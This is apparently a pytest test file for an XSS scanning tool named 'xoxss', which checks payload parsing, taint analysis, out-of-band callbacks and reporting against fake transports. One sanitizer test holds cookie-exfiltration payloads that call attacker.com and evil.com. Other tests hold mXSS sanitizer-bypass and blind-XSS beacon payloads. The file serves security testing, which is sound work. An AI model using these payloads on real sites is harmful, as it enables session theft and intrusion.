"""Coverage-gap tests for under-exercised modules (Phase B).

Targets the lowest-covered files from the 66% baseline measurement with
loopback/fake transports only: cli_display listings, AI fallback parsing
with an injected transport, tree-sitter CST taint (skipped without the
parser), WebSocket handler analysis, per-character probe analysis, the
execution oracle with a fake browser, and the interactsh protocol
(disabled without `cryptography`).
"""

from __future__ import annotations

import asyncio
import base64
import json
from argparse import Namespace
from typing import Any, Dict, List, Optional, cast

import pytest

from xoxss.analysis.ai import AIAnalyzer, parse_ai_response, sanitize_payloads
from xoxss.analysis.cst_taint import AVAILABLE as CST_AVAILABLE
from xoxss.analysis.cst_taint import analyze_javascript_cst
from xoxss.analysis.per_char import PerCharProbe, ProbeContext
from xoxss.analysis.websocket import WebSocketAnalyzer, extract_websocket_urls
from xoxss.cli_display import (
    print_encoders,
    print_payload_catalog,
    print_payloads,
    print_tampers,
)
from xoxss.core.execution_oracle import ExecutionOracle
from xoxss.oob.interactsh import (
    InteractshClient,
    correlation_id,
    decrypt_message,
    encrypt_message,
    generate_keypair,
    random_secret,
    zbase32,
)
from xoxss.utils.console import Console


def _crypto_available() -> bool:
    try:
        import cryptography  # noqa: F401

        return True
    except Exception:
        return False


# --------------------------------------------------------------------------- #
# cli_display
# --------------------------------------------------------------------------- #


def test_print_tampers_and_encoders(capsys: Any) -> None:
    print_tampers()
    out = capsys.readouterr().out
    assert "Available tamper transforms" in out
    assert "all" in out
    print_encoders()
    out = capsys.readouterr().out
    assert "Available encoders" in out


def test_print_payload_catalog(capsys: Any) -> None:
    print_payload_catalog()
    out = capsys.readouterr().out
    assert "Bundled payload catalog" in out


def test_print_payloads_lists_contexts_and_packs(capsys: Any) -> None:
    print_payloads()
    out = capsys.readouterr().out
    assert "[html]" in out
    assert "Bundled LazyXss pack" in out


# --------------------------------------------------------------------------- #
# AI fallback (injected transport)
# --------------------------------------------------------------------------- #


def test_parse_ai_response_tolerant_shapes() -> None:
    assert parse_ai_response("") == {"analysis": "", "payloads": []}
    fenced = parse_ai_response('```json\n{"analysis": "a", "payloads": ["<svg onload=alert(1)>"]}\n```')
    assert fenced["payloads"] == ["<svg onload=alert(1)>"]
    bare = parse_ai_response('garbage ["<svg onload=alert(1)>"] tail')
    assert bare["payloads"] == ["<svg onload=alert(1)>"]
    assert parse_ai_response("no json here") == {"analysis": "", "payloads": []}


def test_sanitize_payloads_drops_exfiltration() -> None:
    out = sanitize_payloads(
        [
            "<script>fetch('https://attacker.com/?c='+document.cookie)</script>",
            "<script>fetch('http%3A%2F%2Fevil.com%2Fx')</script>",
            "<svg onload=alert(1)>",
            "<svg onload=alert(1)>",
        ]
    )
    assert "<svg onload=alert(1)>" in out
    assert all("attacker.com" not in p and "evil.com" not in p for p in out)
    assert len(out) == len(set(out))


def test_ai_analyzer_fake_transport_and_cache() -> None:
    calls = {"n": 0}

    async def transport(system_prompt: str, user_prompt: str) -> Optional[str]:
        calls["n"] += 1
        return json.dumps({"analysis": "ctx", "payloads": ["<svg onload=alert(1)>", "<script>alert(2)</script>"]})

    analyzer = AIAnalyzer("test-key", transport=transport, console=Console(quiet=True, log_file=None))
    assert analyzer.available() is True

    async def scenario() -> None:
        first = await analyzer.generate_payloads(
            endpoint="https://target.test/?q=1", param_name="q", context="html"
        )
        assert first == ["<svg onload=alert(1)>", "<script>alert(2)</script>"]
        second = await analyzer.generate_payloads(
            endpoint="https://target.test/?q=1", param_name="q", context="html"
        )
        assert second == first

    asyncio.run(scenario())
    assert calls["n"] == 1  # second call served from cache


def test_ai_analyzer_unavailable_without_key() -> None:
    analyzer = AIAnalyzer("", transport=None, console=Console(quiet=True, log_file=None))
    assert analyzer.available() is False

    async def scenario() -> None:
        assert await analyzer.generate_payloads(endpoint="https://t/", param_name="q") == []

    asyncio.run(scenario())


# --------------------------------------------------------------------------- #
# CST taint (tree-sitter; skipped without the parser)
# --------------------------------------------------------------------------- #


@pytest.mark.skipif(not CST_AVAILABLE, reason="tree-sitter not installed")
def test_cst_taint_unsanitized_and_sanitized_flows() -> None:
    flows = analyze_javascript_cst("var x = location.hash; el.innerHTML = x;", "https://example.test/a.js")
    assert any(f.source == "location.hash" and f.sink == "innerHTML" and not f.sanitized for f in flows)

    flows = analyze_javascript_cst(
        "el.innerHTML = DOMPurify.sanitize(location.hash);", "https://example.test/a.js"
    )
    assert flows
    assert all(f.sanitized for f in flows if f.sink == "innerHTML")

    assert analyze_javascript_cst("var x = 1;", "https://example.test/a.js") == []


# --------------------------------------------------------------------------- #
# WebSocket analyzer
# --------------------------------------------------------------------------- #


def test_websocket_handler_analysis() -> None:
    analyzer = WebSocketAnalyzer()
    js = "const ws = new WebSocket('wss://example.test/socket'); ws.onmessage = e => { out.innerHTML = e.data; };"
    vulns = analyzer.analyze_websocket_handlers(js, "zxmarker")
    assert vulns
    assert any("innerHTML" in v.description for v in vulns)
    assert analyzer.analyze_websocket_handlers("var x = 1;", "m") == []
    assert analyzer.check_websocket_origin_validation("if (e.origin !== ok) return;") is True
    assert analyzer.generate_websocket_test_message("zx1").count("zx1") >= 1


def test_extract_websocket_urls_resolves_relative() -> None:
    urls = extract_websocket_urls("new WebSocket('/chat'); new WebSocket('wss://ex.test/ws')", "https://example.test/app/")
    assert "wss://example.test/chat" in urls or "https://example.test/chat" in urls
    assert "wss://ex.test/ws" in urls


# --------------------------------------------------------------------------- #
# Per-character probe
# --------------------------------------------------------------------------- #


def test_per_char_probe_generation_and_analysis() -> None:
    probe = PerCharProbe()
    marker = "zxperchar1"
    generated = probe.generate_probe_string(marker)
    assert generated.count(marker) >= 3

    analysis = probe.analyze_probe(f'<div title="{generated}">x</div>', marker)
    assert '"' in analysis.surviving_chars
    assert analysis.detected_context != ProbeContext.UNKNOWN

    escaped = probe.analyze_probe(f"<p>&lt;{marker} {marker}</p>", marker)
    assert "<" in escaped.escaped_chars or "<" in escaped.encoded_chars

    missing = probe.analyze_probe("<p>nothing here</p>", marker)
    assert missing.position == -1 or missing.surviving_chars == set()


# --------------------------------------------------------------------------- #
# Execution oracle (fake browser)
# --------------------------------------------------------------------------- #


class _FakePage:
    def __init__(self, telemetry_queue: List[Dict[str, Any]]) -> None:
        self.queue = list(telemetry_queue)
        self.scripts: List[str] = []

    async def evaluate(self, script: str, *args: Any) -> Any:
        self.scripts.append(script)
        if self.queue:
            return self.queue.pop(0)
        return {}


class _FakeBrowser:
    def __init__(self, telemetry_queue: List[Dict[str, Any]]) -> None:
        self.page = _FakePage(telemetry_queue)
        self.navigated: List[str] = []

    async def navigate(self, url: str) -> str:
        self.navigated.append(url)
        return ""

    async def screenshot(self, path: str) -> str:
        return path


def test_oracle_no_browser_is_potential() -> None:
    oracle = ExecutionOracle(page_timeout=0.2)
    verdict = asyncio.run(oracle.verify_url_payload(None, "https://example.test/", "tok123"))
    assert verdict.status == "POTENTIAL"
    assert verdict.executed is False


def test_oracle_verified_token_confirms() -> None:
    token = "zxtok12345"
    browser = _FakeBrowser([{"verified": [{"token": token}]}])
    oracle = ExecutionOracle(page_timeout=1.0)
    verdict = asyncio.run(
        oracle.verify_url_payload(browser, "https://example.test/", token, screenshot_path="/tmp/s.png")
    )
    assert verdict.status == "CONFIRMED"
    assert verdict.executed is True
    assert verdict.screenshot == "/tmp/s.png"


def test_oracle_sink_only_is_potential() -> None:
    token = "zxsink1234"
    browser = _FakeBrowser(
        [{"sinks": [{"value": token, "sink": "innerHTML", "dom_path": "#out"}]}] * 4
    )
    oracle = ExecutionOracle(page_timeout=0.1)
    verdict = asyncio.run(oracle.verify_url_payload(browser, "https://example.test/", token))
    assert verdict.status == "POTENTIAL"
    assert verdict.channel == "sink-reached"


def test_oracle_no_telemetry_is_potential() -> None:
    browser = _FakeBrowser([])
    oracle = ExecutionOracle(page_timeout=0.1)
    verdict = asyncio.run(oracle.verify_url_payload(browser, "https://example.test/", "zxtok999"))
    assert verdict.status == "POTENTIAL"
    assert verdict.executed is False


def test_oracle_storage_and_postmessage_paths() -> None:
    token = "zxstore123"
    browser = _FakeBrowser([{}, {"verified": [{"token": token}]}])
    oracle = ExecutionOracle(page_timeout=1.0)
    verdict = asyncio.run(
        oracle.verify_storage_payload(browser, "https://example.test/app", "localStorage", "k", "<svg onload=alert(1)>", token)
    )
    assert verdict.status == "CONFIRMED"
    assert any("localStorage.setItem" in s for s in browser.page.scripts)

    browser2 = _FakeBrowser([{}, {"verified": [{"token": token}]}])
    verdict2 = asyncio.run(
        oracle.verify_postmessage_payload(browser2, "https://example.test/app", "<svg onload=alert(1)>", token)
    )
    assert verdict2.status == "CONFIRMED"


# --------------------------------------------------------------------------- #
# Interactsh protocol primitives + client seams
# --------------------------------------------------------------------------- #


def test_zbase32_and_ids() -> None:
    encoded = zbase32(b"\x00" * 16)
    assert len(encoded) == 26
    assert set(encoded) <= set("ybndrfg8ejkmcpqxot1uwisza345h769")
    assert zbase32(b"hello") == zbase32(b"hello") != zbase32(b"hellp")
    cid = correlation_id()
    assert len(cid) == 20
    assert set(cid) <= set("0123456789abcdefghijklmnopqrstuv")
    secret = random_secret()
    left, right = secret.split("-")
    assert len(left) == 32 and len(right) == 16


@pytest.mark.skipif(not _crypto_available(), reason="cryptography not installed")
def test_interactsh_encrypt_decrypt_roundtrip() -> None:
    private_key, _public_b64 = generate_keypair()
    aes_b64, ct_b64 = encrypt_message(private_key.public_key(), b"hello interactsh")
    assert decrypt_message(private_key, aes_b64, ct_b64) == b"hello interactsh"


@pytest.mark.skipif(not _crypto_available(), reason="cryptography not installed")
def test_interactsh_client_decode_and_poll_seams() -> None:
    client = InteractshClient(Console(quiet=True, log_file=None), server="oast.pro")
    client.host = "oast.pro"
    label_url = client.callback_for("bmarker777")
    assert label_url.startswith("https://")
    assert label_url.endswith(".oast.pro")
    assert client.callback_for("bmarker777") == label_url  # stable per marker

    assert client._decode_interaction({"a": 1}) == {"a": 1}
    assert client._decode_interaction(json.dumps({"b": 2})) == {"b": 2}
    b64 = base64.b64encode(json.dumps({"c": 3}).encode()).decode()
    assert client._decode_interaction(b64) == {"c": 3}
    assert client._decode_interaction("") is None
    assert client._decode_interaction(12345) is None

    hit = client._hit_from_interaction(
        {"raw-request": "GET /?m=bmarker777 HTTP/1.1", "protocol": "http", "full-id": "x1", "remote-address": "5.6.7.8"}
    )
    assert hit is not None and hit.marker == "bmarker777" and hit.remote_address == "5.6.7.8"
    assert client._hit_from_interaction({"raw-request": "GET / HTTP/1.1"}) is None


@pytest.mark.skipif(not _crypto_available(), reason="cryptography not installed")
def test_interactsh_poll_with_fake_session() -> None:
    client = InteractshClient(Console(quiet=True, log_file=None), server="oast.pro")
    client.host = "oast.pro"
    client._registered = True
    client.server_url = "https://oast.pro"
    client.callback_for("bpoll999")

    interaction = {"raw-request": "GET /?m=bpoll999 HTTP/1.1", "protocol": "http", "remote-address": "9.9.9.9"}

    class _Response:
        status = 200

        async def text(self) -> str:
            return json.dumps({"data": [interaction], "aes_key": ""})

    class _Session:
        def get(self, url: str, **_kwargs: Any) -> Any:
            class _CM:
                async def __aenter__(self) -> _Response:
                    return _Response()

                async def __aexit__(self, *exc: Any) -> None:
                    return None

            return _CM()

    client.session = _Session()  # type: ignore[assignment]
    hits = asyncio.run(client.poll())
    assert [h.marker for h in hits] == ["bpoll999"]


def test_interactsh_unregistered_poll_is_empty() -> None:
    client = InteractshClient(Console(quiet=True, log_file=None), server="oast.pro")
    assert asyncio.run(client.poll()) == []
    assert client._normalise_servers("oast.pro, https://x.test/") == ["https://oast.pro", "https://x.test"]


# --------------------------------------------------------------------------- #
# Parameter harvesting / risk ranking
# --------------------------------------------------------------------------- #


def test_parameter_risk_tiers() -> None:
    from xoxss.scan.parameters import parameter_risk

    assert parameter_risk("redirect") == "high"
    assert parameter_risk("callback_url") == "high"
    assert parameter_risk("utm_source") == "low"
    assert parameter_risk("gclid") == "low"
    assert parameter_risk("color") == "normal"
    assert parameter_risk("") == "low"


def test_parse_wayback_shapes_and_filters() -> None:
    from xoxss.scan.parameters import ParameterHarvester

    text = (
        "https://example.test/a?q=1\n"
        "https://sub.example.test/b?x=2\n"
        "https://other.test/c?q=3\n"
        "https://example.test/img.png\n"
        "https://example.test/a?q=1\n"
        "not-a-url\n"
    )
    urls = ParameterHarvester.parse_wayback(text, "example.test")
    assert urls == ["https://example.test/a?q=1", "https://sub.example.test/b?x=2"]

    as_json = ParameterHarvester.parse_wayback(
        '[["https://example.test/j?q=1"], {"original": "https://example.test/k?q=2"}]',
        "example.test",
    )
    assert as_json == ["https://example.test/j?q=1", "https://example.test/k?q=2"]
    assert ParameterHarvester.parse_wayback("", "example.test") == []


def test_harvest_ranks_and_dedupes() -> None:
    from xoxss.scan.parameters import ParameterHarvester

    harvester = ParameterHarvester(cast(Any, FakeHttpUnused()), Console(quiet=True, log_file=None))
    report = harvester.harvest(
        [
            "https://example.test/s?utm_source=x&redirect=/home",
            "https://example.test/s?utm_source=y&q=1",
            "https://example.test/s?utm_source=y&q=1",
            "not a url",
        ],
        domain="example.test",
        source="test",
    )
    names = [c.name for c in report.candidates]
    # q and redirect are both high-value; utm_source (low) ranks last.
    assert names.index("redirect") < names.index("utm_source")
    assert "q" in names
    by_name = {c.name: c for c in report.candidates}
    assert by_name["utm_source"].count == 2
    assert by_name["redirect"].risk == "high"


def test_from_names_and_pairs() -> None:
    from xoxss.scan.parameters import ParameterHarvester

    harvester = ParameterHarvester(cast(Any, FakeHttpUnused()), Console(quiet=True, log_file=None))
    report = harvester.from_names("https://example.test/s", ["next", "q", "next", " "], source="arjun")
    assert [c.name for c in report.candidates] == ["next", "q"]
    assert report.sources == {"arjun": 1}
    assert harvester.from_names("not a url", ["q"]).candidates == []

    paired = harvester.from_pairs("https://example.test/p", [("token", "1"), ("", "x")], source="post")
    assert [c.name for c in paired.candidates] == ["token"]


class FakeHttpUnused:
    async def get(self, url: str, **_kwargs: Any) -> Any:
        raise AssertionError("no network expected")


def test_wayback_collector_success_and_http_error() -> None:
    from xoxss.scan.parameters import ParameterHarvester

    class _Resp:
        def __init__(self, status: int = 200, text: str = "", error: Any = None) -> None:
            self.status = status
            self.text = text
            self.error = error

    class _OkHttp:
        async def get(self, url: str, **_kwargs: Any) -> _Resp:
            return _Resp(200, "https://example.test/old?q=9\n")

    class _ErrHttp:
        async def get(self, url: str, **_kwargs: Any) -> _Resp:
            return _Resp(403, "blocked")

    ok = ParameterHarvester(cast(Any, _OkHttp()), Console(quiet=True, log_file=None))
    assert asyncio.run(ok.wayback("example.test")) == ["https://example.test/old?q=9"]

    err = ParameterHarvester(cast(Any, _ErrHttp()), Console(quiet=True, log_file=None))
    assert asyncio.run(err.wayback("example.test")) == []


# --------------------------------------------------------------------------- #
# Recon error branches: failing finders degrade to [] + recorded errors
# --------------------------------------------------------------------------- #


class _RaisingFinder:
    def __init__(self, *_args: Any, **_kwargs: Any) -> None:
        raise RuntimeError("boom")


def _recon_scanner(tmp_path: Any) -> Any:
    from xoxss.core.config import ScanConfig
    from xoxss.scanner import XSSScanner as _Scanner

    config = ScanConfig(
        target="https://example.test/",
        no_browser=True,
        no_state=True,
        no_resume=True,
        openapi=True,
        fuzz_paths=True,
        mine_params=True,
        external_tools=True,
        timeout=3,
        state_dir=str(tmp_path / "state"),
    )
    return _Scanner(config.target, config, Console(quiet=True, log_file=None))


def test_recon_openapi_failure_is_recorded(tmp_path: Any, monkeypatch: Any) -> None:
    from xoxss.scan import recon_ops

    monkeypatch.setattr(recon_ops, "OpenAPIFinder", _RaisingFinder)
    scanner = _recon_scanner(tmp_path)
    assert asyncio.run(scanner._recon_openapi()) == []
    sources = [e.get("source") for e in scanner.state.extra.get("recon_errors", [])]
    assert "OpenAPI discovery" in sources


def test_recon_fuzz_failure_is_recorded(tmp_path: Any, monkeypatch: Any) -> None:
    from xoxss.scan import recon_ops

    monkeypatch.setattr(recon_ops, "DirFuzzer", _RaisingFinder)
    scanner = _recon_scanner(tmp_path)
    assert asyncio.run(scanner._recon_fuzz()) == []
    sources = [e.get("source") for e in scanner.state.extra.get("recon_errors", [])]
    assert "path fuzzing" in sources


def test_recon_mine_failure_is_recorded(tmp_path: Any, monkeypatch: Any) -> None:
    from xoxss.scan import recon_ops

    monkeypatch.setattr(recon_ops, "ParameterMiner", _RaisingFinder)
    scanner = _recon_scanner(tmp_path)
    assert asyncio.run(scanner._recon_mine()) == []
    sources = [e.get("source") for e in scanner.state.extra.get("recon_errors", [])]
    assert "parameter mining" in sources


def test_recon_external_ctor_failure_is_recorded(tmp_path: Any, monkeypatch: Any) -> None:
    from xoxss.scan import recon_ops

    monkeypatch.setattr(recon_ops, "ExternalToolkit", _RaisingFinder)
    scanner = _recon_scanner(tmp_path)
    assert asyncio.run(scanner._recon_external("example.test", "https")) == []
    sources = [e.get("source") for e in scanner.state.extra.get("recon_errors", [])]
    assert "external recon" in sources


# --------------------------------------------------------------------------- #
# Phase E: blind classification, registration expiry, SARIF stability,
# audit chain head, replay auth-expiry distinction
# --------------------------------------------------------------------------- #


def test_sarif_document_stable_across_builds() -> None:
    from xoxss.core.finding import Finding
    from xoxss.reports.sarif import build_sarif_document

    finding = Finding(
        kind="Reflected XSS",
        url="https://example.test/?q=x",
        parameter="q",
        method="GET",
        payload="<script>alert(1)</script>",
        evidence="marker reflected",
        confidence="high",
    )
    kwargs: Dict[str, Any] = {"target": "https://example.test/", "timestamp": "2026-01-01T00:00:00Z"}
    first = build_sarif_document([finding], **kwargs)
    second = build_sarif_document([finding], **kwargs)
    assert first == second
    results = first["runs"][0]["results"]
    assert results
    assert results[0].get("partialFingerprints")


def _oob_scanner(tmp_path: Any, marker: str) -> Any:
    from types import SimpleNamespace

    from xoxss.oob.base import MarkerRegistration

    scanner = _recon_scanner(tmp_path)
    registration = MarkerRegistration(
        marker=marker,
        callback="https://cb.example/",
        url="https://example.test/?q=1",
        parameter="q",
        method="GET",
        payload="<script>alert(1)</script>",
    )
    scanner.oob = SimpleNamespace(
        registrations={marker: registration},
        source=SimpleNamespace(name="fake"),
    )
    return scanner


def test_blind_dns_callback_capped_below_confirmed(tmp_path: Any) -> None:
    from xoxss.oob.base import OOBHit

    scanner = _oob_scanner(tmp_path, "bdns12345")
    scanner._confirm_oob(
        OOBHit(marker="bdns12345", protocol="dns", remote_address="1.2.3.4", raw="dns query bdns12345", timestamp="", full_id="", source="fake")
    )
    assert scanner.findings
    finding = scanner.findings[-1]
    assert "DNS" in finding.kind
    assert finding.confidence == "high"


def test_blind_http_callback_confirms(tmp_path: Any) -> None:
    from xoxss.oob.base import OOBHit

    scanner = _oob_scanner(tmp_path, "bhttp1234")
    scanner._confirm_oob(
        OOBHit(marker="bhttp1234", protocol="http", remote_address="1.2.3.4", raw="GET /?m=bhttp1234", timestamp="", full_id="", source="fake")
    )
    finding = scanner.findings[-1]
    assert finding.kind == "Blind XSS (callback confirmed)"
    assert finding.confidence == "confirmed"


def test_oob_registration_expiry() -> None:
    from xoxss.oob.base import OOBHit, OOBManager

    class _Source:
        name = "fake"

        def callback_for(self, marker: str) -> str:
            return f"https://cb.example/{marker}"

        async def poll(self) -> List[Any]:
            return [OOBHit(marker="bexpire1", protocol="http", remote_address="1.1.1.1", raw="m=bexpire1", timestamp="", full_id="", source="fake")]

    manager = OOBManager(Console(quiet=True, log_file=None), _Source())  # type: ignore[arg-type]
    registration = manager.allocate("bexpire1", "https://example.test/", "q", "GET")
    registration.created_epoch -= 90000  # older than the 24h TTL

    async def scenario() -> None:
        assert await manager.poll_once() == []
        assert "bexpire1" not in manager.registrations

    asyncio.run(scenario())

    fresh_manager = OOBManager(Console(quiet=True, log_file=None), _Source())  # type: ignore[arg-type]
    fresh_manager.allocate("bexpire1", "https://example.test/", "q", "GET")

    async def fresh_scenario() -> None:
        hits = await fresh_manager.poll_once()
        assert [h.marker for h in hits] == ["bexpire1"]

    asyncio.run(fresh_scenario())


def test_console_audit_summary_matches_chain(tmp_path: Any) -> None:
    events = tmp_path / "events.jsonl"
    console = Console(quiet=True, log_file=None, events_file=str(events))
    console.event("one", a=1)
    console.event("two", b=2)
    summary = console.audit_summary()
    assert summary["events"] == 2
    last = json.loads(events.read_text(encoding="utf-8").splitlines()[-1])
    assert summary["head"] == last["hash"]


def test_replay_distinguishes_auth_expiry(tmp_path: Any, capsys: Any) -> None:
    import threading
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from types import SimpleNamespace

    from xoxss.replay import run_replay

    class _Handler(BaseHTTPRequestHandler):
        def log_message(self, _fmt: str, *_a: Any) -> None:
            return

        def do_GET(self) -> None:
            body = b"login required"
            self.send_response(401)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        host, port = server.server_address[:2]
        base = f"http://{host}:{port}"
        report = {
            "findings": [
                {
                    "finding_id": "abc12345",
                    "kind": "Reflected XSS",
                    "payload": "<script>alert(1)</script>",
                    "method": "GET",
                    "url": base + "/echo?q=x",
                    "request": {"method": "GET", "url": base + "/echo?q=x", "headers": {}, "body": ""},
                }
            ]
        }
        report_path = tmp_path / "report.json"
        report_path.write_text(json.dumps(report), encoding="utf-8")
        args = SimpleNamespace(
            replay="abc12345",
            replay_report=str(report_path),
            report_dir=str(tmp_path),
            headers=None,
            cookies=None,
            cookie_file=None,
            timeout=5,
            proxy=None,
            insecure=False,
            max_response_bytes=1024 * 1024,
            http2=False,
            impersonate=None,
            no_browser=True,
            confirm="http",
        )
        asyncio.run(run_replay(cast(Namespace, args), Console(quiet=False, log_file=None)))
        out = capsys.readouterr().out
        assert '"auth_expired": true' in out
        assert "credentials may have expired" in out
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2)


# --------------------------------------------------------------------------- #
# Phase D: declarative-partial/template payloads, CSS blind, mXSS ordering
# --------------------------------------------------------------------------- #


def test_pools_contain_declarative_and_reassembly_shapes() -> None:
    from xoxss.detection.payload import PayloadGenerator
    from xoxss.scan.payloads import DEFAULT_PAYLOADS

    joined = "\n".join(DEFAULT_PAYLOADS["html"])
    assert "<template for=" in joined
    assert "<template patchsrc=" in joined
    assert "constructor.constructor" in joined

    html_templates = " ".join(PayloadGenerator.HTML_PAYLOADS)
    assert "<template for=" in html_templates
    assert "constructor.constructor" in html_templates


def test_blind_payloads_include_css_import_beacon() -> None:
    from xoxss.detection.payload import build_blind_payloads

    payloads = build_blind_payloads("http://127.0.0.1:9999/cb?m=abc", "bmarker1", "html")
    templates = [p.template for p in payloads]
    assert any("@import" in t for t in templates)
    assert any("new Image" in t for t in templates)
    script_ctx = build_blind_payloads("http://127.0.0.1/cb", "bmarker1", "script")
    assert not any("@import" in p.template for p in script_ctx)


def test_prioritize_mxss_payloads_ordering() -> None:
    from xoxss.scan.probe import _is_mxss_shape, prioritize_mxss_payloads

    templates = [
        "<script>{m}</script>",
        "<math><mtext><table><mglyph><style><!--</style><img title=\"--><img src=x onerror={m}>\">",
        "<img src=x onerror=\"{m}\">",
        "<svg>" * 600 + "<style><img src=x onerror={m}>",
    ]
    assert _is_mxss_shape(templates[1]) is True
    assert _is_mxss_shape(templates[3]) is True
    assert _is_mxss_shape(templates[0]) is False

    plain = prioritize_mxss_payloads(templates, [])
    assert plain == templates
    ordered = prioritize_mxss_payloads(templates, ["DOMPurify"])
    assert ordered[0] == templates[1] and ordered[1] == templates[3]
    assert set(ordered) == set(templates)


# --------------------------------------------------------------------------- #
# Phase F/G: baseline telemetry counters, report surfacing
# --------------------------------------------------------------------------- #


def test_baseline_manager_telemetry_counters() -> None:
    import time as _time

    from xoxss.scan.differential import BaselineManager, BaselineRecord

    manager = BaselineManager()
    key = manager.make_key(method="GET", url="https://example.test/?q=1", parameter="q")
    assert manager.get(key) is None
    record = BaselineRecord(
        baseline_id="b1", key=key, endpoint="https://example.test/?q=1", method="GET",
        parameter="q", source="baseline_get", valid=True,
        captured_monotonic=_time.monotonic() - 100,
    )
    manager.store(record)
    assert manager.get(key) is not None
    assert manager.get(key, max_age_seconds=10) is None  # expired
    stats = manager.stats()
    assert stats["captures"] == 1
    assert stats["hits"] == 1
    assert stats["misses"] == 2  # initial miss + expired miss
    assert stats["expired"] == 1

    fresh = BaselineRecord(
        baseline_id="b2", key=key, endpoint="https://example.test/?q=1", method="GET",
        parameter="q", source="baseline_get", valid=True,
    )
    manager.store(fresh)
    manager.invalidate(key, "test_reason")
    assert manager.stats()["invalidated"] == 1
    assert manager.get(key) is None


def test_summary_dom_surface_section(capsys: Any) -> None:
    from types import SimpleNamespace

    from xoxss.reports.summary import SummaryMixin

    fake = SimpleNamespace(
        console=Console(quiet=False, log_file=None),
        state=SimpleNamespace(
            extra={
                "dom_surface_sanitizers": ["DOMPurify"],
                "dom_surface": {
                    "clobber_candidates": [{"global": "mGlobals", "property": "launch", "url": "https://example.test/"}],
                    "pp_candidates": [{"url": "https://example.test/a.js"}],
                },
                "csp_gadgets": [{"endpoint": "https://example.test/api/jsonp"}],
            }
        ),
    )
    SummaryMixin._print_dom_surface_section(fake)  # type: ignore[arg-type]
    out = capsys.readouterr().out
    assert "DOM surface" in out
    assert "DOMPurify" in out
    assert "mGlobals.launch" in out
    assert "/api/jsonp" in out


def test_json_report_exposes_dom_surface_and_baseline_stats(tmp_path: Any) -> None:
    from xoxss.reports.json import report_payload

    scanner = _recon_scanner(tmp_path)
    scanner.state.extra["dom_surface"] = {"clobber_candidates": [{"global": "g", "property": "p"}]}
    scanner.state.extra["dom_surface_sanitizers"] = ["DOMPurify"]
    scanner.state.extra["csp_gadgets"] = [{"endpoint": "https://example.test/api/jsonp"}]
    payload = report_payload(scanner)
    assert payload["sanitizers"] == ["DOMPurify"]
    assert payload["csp_gadgets"][0]["endpoint"].endswith("/api/jsonp")
    assert payload["dom_surface"]["clobber_candidates"]
    assert payload["baselines"]["stats"] == scanner.baselines.stats()
    assert "audit" in payload
